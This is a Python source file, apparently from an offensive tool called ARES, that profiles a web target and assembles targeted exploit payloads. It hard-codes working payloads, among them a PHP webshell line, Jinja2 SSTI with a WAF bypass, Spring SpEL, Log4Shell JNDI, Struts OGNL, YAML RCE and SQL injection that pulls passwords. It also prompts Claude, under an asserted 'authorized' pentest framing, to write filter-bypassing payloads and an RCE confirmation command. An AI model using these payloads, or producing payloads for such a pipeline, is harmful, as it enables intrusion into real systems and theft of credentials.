"""ARES Target Intelligence Profile (TIP)
=========================================
Before spraying anything, understand what we're looking at.
Then make surgical strikes based on what we know.

The difference between success and failure on hardened targets:
  WRONG: try all 8749 payloads → get blocked → fail
  RIGHT: understand the stack → find the one vulnerable path → win

Steps:
  1. Passive fingerprint — headers, cookies, HTML comments, JS imports
  2. Error harvest — send malformed inputs, read what breaks
  3. Code analysis — Claude reads the actual HTML/JS and identifies logic
  4. Attack surface map — exact params, endpoints, and input types
  5. Vulnerability prediction — for THIS stack, what's most likely
  6. Precision payload generation — 5 targeted payloads, not 8000 generic ones
"""

from __future__ import annotations
import asyncio
import json
import re
import time
import os
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

# Load AI
_env = Path(__file__).parent.parent / '.env'
if _env.exists():
    for line in _env.read_text().splitlines():
        if '=' in line and not line.startswith('#'):
            k, v = line.strip().split('=', 1)
            os.environ.setdefault(k, v)
try:
    import anthropic
    AI = anthropic.Anthropic()
    AI_ON = True
except:
    AI = None
    AI_ON = False


@dataclass
class TechStack:
    language: str = 'unknown'      # php, python, java, node, ruby, go
    framework: str = 'unknown'     # flask, express, spring, laravel, django, rails
    server: str = 'unknown'        # apache, nginx, iis, tomcat
    cms: str = ''                  # wordpress, drupal, joomla
    db: str = ''                   # mysql, postgres, mongodb, sqlite
    waf: str = ''                  # cloudflare, modsecurity, sucuri, aws-waf
    version: str = ''
    confidence: float = 0.0


@dataclass
class InputSurface:
    """A single discovered input point on the target."""
    endpoint: str
    param: str
    method: str = 'GET'
    input_type: str = 'text'       # text, file, json, header, cookie
    context: str = ''              # what the param appears to do
    reaches_code: bool = False     # does it touch dangerous functions?
    filter_type: str = ''          # what filtering is applied
    bypass_hint: str = ''         # hint for bypassing the filter


@dataclass
class TargetIntelligence:
    """Everything we know about the target before attacking."""
    target: str
    port: int
    tech: TechStack = field(default_factory=TechStack)
    inputs: list[InputSurface] = field(default_factory=list)
    vuln_predictions: list[dict] = field(default_factory=list)
    targeted_payloads: list[dict] = field(default_factory=list)
    raw_html: str = ''
    raw_headers: dict = field(default_factory=dict)
    error_messages: list[str] = field(default_factory=list)
    interesting_comments: list[str] = field(default_factory=list)
    js_endpoints: list[str] = field(default_factory=list)
    analysis_time: float = 0.0


class TargetIntelligenceEngine:
    """
    Builds a complete intelligence profile before attacking.
    Uses Claude to read the actual code and reason about it.
    """

    def __init__(self, target: str, port: int):
        self.target = target
        self.port = port
        self.base_url = f'http://{target}:{port}' if port != 443 else f'https://{target}'

    async def _fetch(self, path: str, method: str = 'GET',
                     headers: dict = None, body: str = None,
                     timeout: int = 8) -> tuple[int, str, dict]:
        from tools.red.web_exploit import _http_request
        try:
            st, body_resp, hdrs = await _http_request(
                self.target, self.port, path,
                method=method, body=body, headers=headers, timeout=timeout)
            return st, body_resp, hdrs
        except Exception as e:
            return 0, '', {}

    # ════════════════════════════════════════════════════════
    #  STEP 1: PASSIVE FINGERPRINT
    # ════════════════════════════════════════════════════════

    async def fingerprint(self) -> TechStack:
        """Read headers, HTML, JS to identify the tech stack."""
        tech = TechStack()

        st, body, headers = await self._fetch('/')
        if st == 0:
            return tech

        # ── Server headers ──
        server = headers.get('server', '').lower()
        powered = headers.get('x-powered-by', '').lower()
        content_type = headers.get('content-type', '').lower()

        if 'apache' in server: tech.server = 'apache'
        elif 'nginx' in server: tech.server = 'nginx'
        elif 'iis' in server: tech.server = 'iis'
        elif 'tomcat' in server or 'coyote' in server: tech.server = 'tomcat'
        elif 'gunicorn' in server or 'uvicorn' in server: tech.server = 'python'

        if 'php' in powered or 'php' in server:
            tech.language = 'php'
            ver = re.search(r'php/(\d+\.\d+)', powered + server, re.I)
            if ver: tech.version = ver.group(1)
        elif 'express' in powered or 'node' in powered:
            tech.language = 'node'
            tech.framework = 'express'
        elif 'python' in powered or 'django' in powered or 'flask' in powered:
            tech.language = 'python'
            if 'django' in powered: tech.framework = 'django'
            elif 'flask' in powered: tech.framework = 'flask'

        # ── Cookie fingerprint ──
        cookies = headers.get('set-cookie', '')
        if 'phpsessid' in cookies.lower(): tech.language = 'php'
        elif 'csrftoken' in cookies.lower(): tech.framework = 'django'
        elif 'rack.session' in cookies.lower(): tech.language = 'ruby'
        elif 'jsessionid' in cookies.lower(): tech.language = 'java'
        elif 'laravel_session' in cookies.lower(): tech.framework = 'laravel'
        elif 'wordpress' in cookies.lower() or 'wp-' in cookies.lower():
            tech.cms = 'wordpress'; tech.language = 'php'

        # ── WAF detection ──
        waf_headers = ['cf-ray', 'cf-cache-status', '__cfduid']
        if any(h in headers for h in waf_headers):
            tech.waf = 'cloudflare'
        elif 'x-sucuri-id' in headers:
            tech.waf = 'sucuri'
        elif 'x-amzn-requestid' in headers or 'x-amz-' in str(headers):
            tech.waf = 'aws-waf'

        # ── HTML analysis ──
        if body:
            body_lower = body.lower()
            # Framework hints in HTML
            if 'wp-content' in body_lower or 'wp-includes' in body_lower:
                tech.cms = 'wordpress'; tech.language = 'php'
            elif 'drupal' in body_lower or 'drupal.settings' in body_lower:
                tech.cms = 'drupal'; tech.language = 'php'
            elif 'joomla' in body_lower:
                tech.cms = 'joomla'; tech.language = 'php'
            elif 'react' in body_lower or '__reactfiber' in body_lower:
                tech.framework = 'react'
            elif 'ng-' in body_lower or 'angular' in body_lower:
                tech.framework = 'angular'
            elif 'vue' in body_lower or '__vue__' in body_lower:
                tech.framework = 'vue'
            elif 'thymeleaf' in body_lower or 'th:' in body_lower:
                tech.framework = 'thymeleaf'; tech.language = 'java'
            elif 'csrf_token' in body_lower or 'csrfmiddlewaretoken' in body_lower:
                if not tech.framework: tech.framework = 'django'

            # DB hints from errors
            if 'mysql' in body_lower: tech.db = 'mysql'
            elif 'postgresql' in body_lower or 'pg_query' in body_lower: tech.db = 'postgres'
            elif 'mongodb' in body_lower: tech.db = 'mongodb'
            elif 'sqlite' in body_lower: tech.db = 'sqlite'
            elif 'oracle' in body_lower: tech.db = 'oracle'

            # Java indicators
            if any(x in body_lower for x in ['struts', 'spring', 'javax.', 'java.lang']):
                tech.language = 'java'
                if 'spring' in body_lower: tech.framework = 'spring'
                elif 'struts' in body_lower: tech.framework = 'struts'

        # Probe for 404 error page to get more info
        _, err_body, _ = await self._fetch('/THIS_DOES_NOT_EXIST_404')
        if err_body:
            for indicator in [
                ('traceback', 'python'), ('syntaxerror', 'python'),
                ('exception in thread', 'java'), ('nullpointerexception', 'java'),
                ('undefined method', 'ruby'), ('cannot get', 'node'),
                ('fatal error', 'php'), ('parse error', 'php'),
            ]:
                if indicator[0] in err_body.lower():
                    if tech.language == 'unknown':
                        tech.language = indicator[1]

        tech.confidence = 0.9 if tech.language != 'unknown' else 0.3
        return tech

    # ════════════════════════════════════════════════════════
    #  STEP 2: ERROR HARVEST — what breaks, what doesn't
    # ════════════════════════════════════════════════════════

    async def harvest_errors(self, endpoints: dict) -> list[str]:
        """Send malformed inputs and read what error messages reveal."""
        errors = []
        probes = [
            ("'", "sqli_quote"),
            ("{{7*7}}", "ssti"),
            ("<script>", "xss"),
            ("../../../etc", "lfi"),
            ("%00", "null"),
        ]

        for ep_path in list(endpoints.keys())[:5]:
            for payload, _ in probes:
                import urllib.parse
                st, body, _ = await self._fetch(f'{ep_path}?q={urllib.parse.quote(payload)}')
                if st >= 500 or any(kw in body.lower() for kw in
                    ['error', 'exception', 'traceback', 'warning', 'syntax', 'fatal',
                     'mysql', 'postgres', 'sqlite', 'undefined', 'null', 'stack trace']):
                    # Extract meaningful error snippet
                    for line in body.split('\n'):
                        line = line.strip()
                        if len(line) > 20 and any(kw in line.lower() for kw in
                            ['error', 'exception', 'line', 'file', 'function', 'class']):
                            errors.append(line[:150])
                            break

        return list(set(errors))[:20]

    # ════════════════════════════════════════════════════════
    #  STEP 3: ATTACK SURFACE MAPPING
    # ════════════════════════════════════════════════════════

    async def map_attack_surface(self, endpoints: dict) -> list[InputSurface]:
        """Find every input point and understand what it does."""
        inputs = []

        for ep_path, ep_info in list(endpoints.items())[:15]:
            body = ep_info.get('body', '') if isinstance(ep_info, dict) else ''
            st, full_body, headers = await self._fetch(ep_path)
            if not full_body and body:
                full_body = body

            # HTML form inputs
            for match in re.finditer(
                r'<(?:input|select|textarea)[^>]*name=["\']([^"\']+)["\'][^>]*(?:type=["\']([^"\']*)["\'])?',
                full_body, re.I):
                param_name = match.group(1)
                input_type = match.group(2) or 'text'

                # Understand what this param does from context
                context = ''
                surrounding = full_body[max(0, match.start()-200):match.end()+200].lower()
                if any(w in surrounding for w in ['search', 'query', 'find']): context = 'search'
                elif any(w in surrounding for w in ['login', 'user', 'pass', 'auth']): context = 'auth'
                elif any(w in surrounding for w in ['file', 'upload', 'attach']): context = 'upload'
                elif any(w in surrounding for w in ['cmd', 'exec', 'run', 'host', 'target']): context = 'command'
                elif any(w in surrounding for w in ['template', 'render', 'view']): context = 'template'
                elif any(w in surrounding for w in ['config', 'setting', 'option']): context = 'config'

                inputs.append(InputSurface(
                    endpoint=ep_path, param=param_name,
                    method='POST' if 'method="post"' in full_body.lower() else 'GET',
                    input_type=input_type, context=context
                ))

            # URL params
            for param in re.findall(r'[?&]([a-zA-Z_][a-zA-Z0-9_]*(?:\[\])?=)', full_body):
                param = param.rstrip('=')
                if param not in [i.param for i in inputs]:
                    context = 'unknown'
                    if any(w in param.lower() for w in ['cmd', 'exec', 'system', 'run']): context = 'command'
                    elif any(w in param.lower() for w in ['file', 'path', 'dir', 'include']): context = 'file'
                    elif any(w in param.lower() for w in ['user', 'auth', 'token', 'key']): context = 'auth'
                    elif any(w in param.lower() for w in ['data', 'config', 'settings']): context = 'data'
                    inputs.append(InputSurface(endpoint=ep_path, param=param, context=context))

            # JSON API params
            if 'json' in headers.get('content-type', '').lower() or '/api' in ep_path:
                for key in re.findall(r'"([a-zA-Z_][a-zA-Z0-9_]*)"\s*:', full_body):
                    if key not in [i.param for i in inputs]:
                        inputs.append(InputSurface(
                            endpoint=ep_path, param=key,
                            method='POST', input_type='json', context='api'))

        return inputs[:50]

    # ════════════════════════════════════════════════════════
    #  STEP 4: CLAUDE ANALYSIS — read the code, reason about it
    # ════════════════════════════════════════════════════════

    async def claude_analyze(self, tip: TargetIntelligence) -> list[dict]:
        """
        Feed the actual target HTML/behavior to Claude.
        Claude reasons about what vulnerabilities exist and generates
        precise payloads for exactly this target.
        """
        if not AI_ON:
            return []

        # Build intelligence brief
        brief = f"""Target: {self.target}:{self.port}
Tech Stack: {tip.tech.language}/{tip.tech.framework} on {tip.tech.server}
CMS: {tip.tech.cms or 'none'} | WAF: {tip.tech.waf or 'none'} | DB: {tip.tech.db or 'unknown'}

Error messages observed:
{chr(10).join(tip.error_messages[:5]) if tip.error_messages else 'None'}

HTML source (key sections):
{tip.raw_html[:3000]}

Input parameters found:
{chr(10).join(f'  {i.endpoint} [{i.method}] param={i.param} context={i.context}' for i in tip.inputs[:20])}
"""

        try:
            resp = AI.messages.create(
                model='claude-sonnet-4-20250514', max_tokens=2000,
                system="""You are an expert penetration tester doing authorized security testing.
Analyze the target intelligence and identify the MOST LIKELY vulnerabilities.
Be surgical — don't list everything, only what will actually work on THIS target.
Focus on the actual code patterns, not generic advice.""",
                messages=[{'role': 'user', 'content': f"""{brief}

Based on this intelligence:
1. What is the MOST LIKELY vulnerability class? (be specific — not "SQLi" but "MySQL error-based in the search param")
2. Which SPECIFIC parameter is the attack vector? (exact endpoint + param name)
3. What filter/WAF is blocking generic payloads?
4. Generate exactly 5 precise payloads that will bypass the specific filter on this specific target.
5. What is the exact command to run to confirm RCE? (something that returns unique output)

Format as JSON:
{{
  "vuln_class": "specific vulnerability",
  "attack_vector": "endpoint?param=",
  "filter_bypass": "what filter and how to bypass",
  "payloads": ["payload1", "payload2", "payload3", "payload4", "payload5"],
  "rce_confirm": "command to confirm",
  "reasoning": "why these will work"
}}"""}]
            )
            text = resp.content[0].text.strip()
            # Extract JSON
            if '```' in text:
                text = re.sub(r'```json?\n?', '', text).replace('```', '').strip()
            start = text.find('{')
            end = text.rfind('}') + 1
            if start >= 0 and end > start:
                analysis = json.loads(text[start:end])
                return [analysis]
        except Exception as e:
            pass
        return []

    # ════════════════════════════════════════════════════════
    #  STEP 5: PRECISION PAYLOAD GENERATION
    # ════════════════════════════════════════════════════════

    def generate_precision_payloads(self, tip: TargetIntelligence) -> list[dict]:
        """Generate targeted payloads based on tech stack intelligence."""
        payloads = []
        lang = tip.tech.language
        fw = tip.tech.framework
        db = tip.tech.db
        waf = tip.tech.waf

        # PHP-specific
        if lang == 'php':
            payloads.extend([
                {'type': 'cmdi', 'payload': '<?php system($_GET[c]); ?>',
                 'context': 'php_eval', 'note': 'PHP eval injection'},
                {'type': 'lfi', 'payload': 'php://filter/convert.base64-encode/resource=index.php',
                 'context': 'include', 'note': 'Read source via php filter'},
                {'type': 'deser', 'payload': 'O:14:"SystemCommand":1:{s:7:"command";s:2:"id";}',
                 'context': 'unserialize', 'note': 'PHP object injection'},
                {'type': 'cmdi', 'payload': '<?php passthru(base64_decode("aWQ=")); ?>',
                 'context': 'upload', 'note': 'Base64 encoded command in upload'},
            ])
            if fw == 'laravel':
                payloads.append({'type': 'deser', 'payload': '__destruct',
                                  'context': 'laravel_chain', 'note': 'Laravel gadget chain'})

        # Python-specific
        elif lang == 'python':
            payloads.extend([
                {'type': 'ssti', 'payload': "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                 'context': 'jinja2', 'note': 'Jinja2 SSTI via config globals'},
                {'type': 'ssti', 'payload': "{{lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}",
                 'context': 'jinja2_waf_bypass', 'note': 'Jinja2 SSTI WAF bypass via hex attr'},
                {'type': 'deser', 'payload': '!!python/object/apply:subprocess.check_output [["id"]]',
                 'context': 'yaml', 'note': 'YAML unsafe_load RCE'},
            ])
            if fw == 'django':
                payloads.append({'type': 'sqli', 'payload': "' UNION SELECT username,password FROM auth_user--",
                                  'context': 'django_orm', 'note': 'Django ORM bypass'})

        # Java-specific
        elif lang == 'java':
            payloads.extend([
                {'type': 'ssti', 'payload': "${T(java.lang.Runtime).getRuntime().exec('id')}",
                 'context': 'spel', 'note': 'Spring SpEL RCE'},
                {'type': 'cmdi', 'payload': '${jndi:ldap://127.0.0.1/exploit}',
                 'context': 'log4shell', 'note': 'Log4Shell JNDI injection'},
                {'type': 'deser', 'payload': 'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==',
                 'context': 'java_deser', 'note': 'Java serialized object'},
                {'type': 'ssti', 'payload': '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
                 'context': 'freemarker', 'note': 'Freemarker SSTI RCE'},
            ])
            if fw == 'struts':
                payloads.append({'type': 'cmdi', 'payload': '%{(#_=@java.lang.Runtime@getRuntime().exec("id"))}',
                                  'context': 'ognl', 'note': 'Struts OGNL injection'})

        # Node.js-specific
        elif lang == 'node':
            payloads.extend([
                {'type': 'proto', 'payload': '{"__proto__":{"admin":true}}',
                 'context': 'lodash_merge', 'note': 'Prototype pollution via __proto__'},
                {'type': 'ssti', 'payload': '{{constructor.constructor("return process")().env}}',
                 'context': 'handlebars', 'note': 'Handlebars SSTI'},
                {'type': 'cmdi', 'payload': '{"rce":true}',
                 'context': 'proto_rce', 'note': 'Proto pollution leading to RCE'},
            ])

        # WAF bypass variants
        if waf == 'cloudflare':
            payloads.extend([
                {'type': 'cmdi', 'payload': 'id\x09',  # tab instead of space
                 'context': 'cf_bypass', 'note': 'Tab char bypasses CF WAF'},
                {'type': 'sqli', 'payload': "/*!50000UNION*//*!50000SELECT*/1,2,3--",
                 'context': 'cf_bypass', 'note': 'MySQL version comment bypass'},
            ])
        elif waf == 'modsecurity':
            payloads.extend([
                {'type': 'cmdi', 'payload': '${IFS}id',
                 'context': 'modsec_bypass', 'note': 'IFS variable bypasses ModSecurity'},
            ])

        # DB-specific SQLi
        if db == 'mysql':
            payloads.extend([
                {'type': 'sqli', 'payload': "' UNION SELECT 1,@@version,3-- -",
                 'context': 'mysql_union', 'note': 'MySQL version extraction'},
                {'type': 'sqli', 'payload': "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT password FROM users LIMIT 1)))-- -",
                 'context': 'mysql_error', 'note': 'MySQL error-based data extraction'},
            ])
        elif db == 'postgres':
            payloads.extend([
                {'type': 'sqli', 'payload': "'; COPY cmd_exec FROM PROGRAM 'id'; --",
                 'context': 'postgres_rce', 'note': 'Postgres COPY FROM PROGRAM RCE'},
            ])

        return payloads

    # ════════════════════════════════════════════════════════
    #  MAIN: Build complete intelligence profile
    # ════════════════════════════════════════════════════════

    async def build_tip(self, endpoints: dict) -> TargetIntelligence:
        """Build the complete Target Intelligence Profile."""
        start = time.time()
        tip = TargetIntelligence(target=self.target, port=self.port)

        print(f'  [TIP] Fingerprinting tech stack...', flush=True)
        tip.tech = await self.fingerprint()
        print(f'  [TIP] Stack: {tip.tech.language}/{tip.tech.framework} on {tip.tech.server}'
              f' | WAF: {tip.tech.waf or "none"} | DB: {tip.tech.db or "?"}', flush=True)

        # Get raw HTML for analysis
        _, tip.raw_html, tip.raw_headers = await self._fetch('/')

        print(f'  [TIP] Mapping attack surface...', flush=True)
        tip.inputs = await self.map_attack_surface(endpoints)
        print(f'  [TIP] Found {len(tip.inputs)} input surfaces', flush=True)

        print(f'  [TIP] Harvesting error messages...', flush=True)
        tip.error_messages = await self.harvest_errors(endpoints)
        if tip.error_messages:
            print(f'  [TIP] {len(tip.error_messages)} error signatures collected', flush=True)
            # Update stack from errors
            for err in tip.error_messages:
                if 'php' in err.lower(): tip.tech.language = 'php'
                elif 'python' in err.lower() or 'traceback' in err.lower(): tip.tech.language = 'python'
                elif 'java' in err.lower() or 'exception' in err.lower(): tip.tech.language = 'java'

        print(f'  [TIP] Generating precision payloads for {tip.tech.language} stack...', flush=True)
        tip.targeted_payloads = self.generate_precision_payloads(tip)

        # Claude analysis — the deep reasoning
        if AI_ON and tip.raw_html:
            print(f'  [TIP] Claude analyzing target intelligence...', flush=True)
            tip.vuln_predictions = await self.claude_analyze(tip)
            if tip.vuln_predictions:
                pred = tip.vuln_predictions[0]
                print(f'  [TIP] Claude predicts: {pred.get("vuln_class", "?")}', flush=True)
                print(f'  [TIP] Attack vector: {pred.get("attack_vector", "?")}', flush=True)
                print(f'  [TIP] Bypass: {pred.get("filter_bypass", "?")}', flush=True)
                # Add Claude's targeted payloads to the front of the list
                for p in pred.get('payloads', []):
                    tip.targeted_payloads.insert(0, {
                        'type': pred.get('vuln_class', 'cmdi').split()[0].lower(),
                        'payload': p,
                        'context': 'claude_targeted',
                        'note': pred.get('reasoning', '')[:80]
                    })

        tip.analysis_time = time.time() - start
        print(f'  [TIP] Intelligence built in {tip.analysis_time:.1f}s — '
              f'{len(tip.targeted_payloads)} precision payloads ready', flush=True)
        return tip
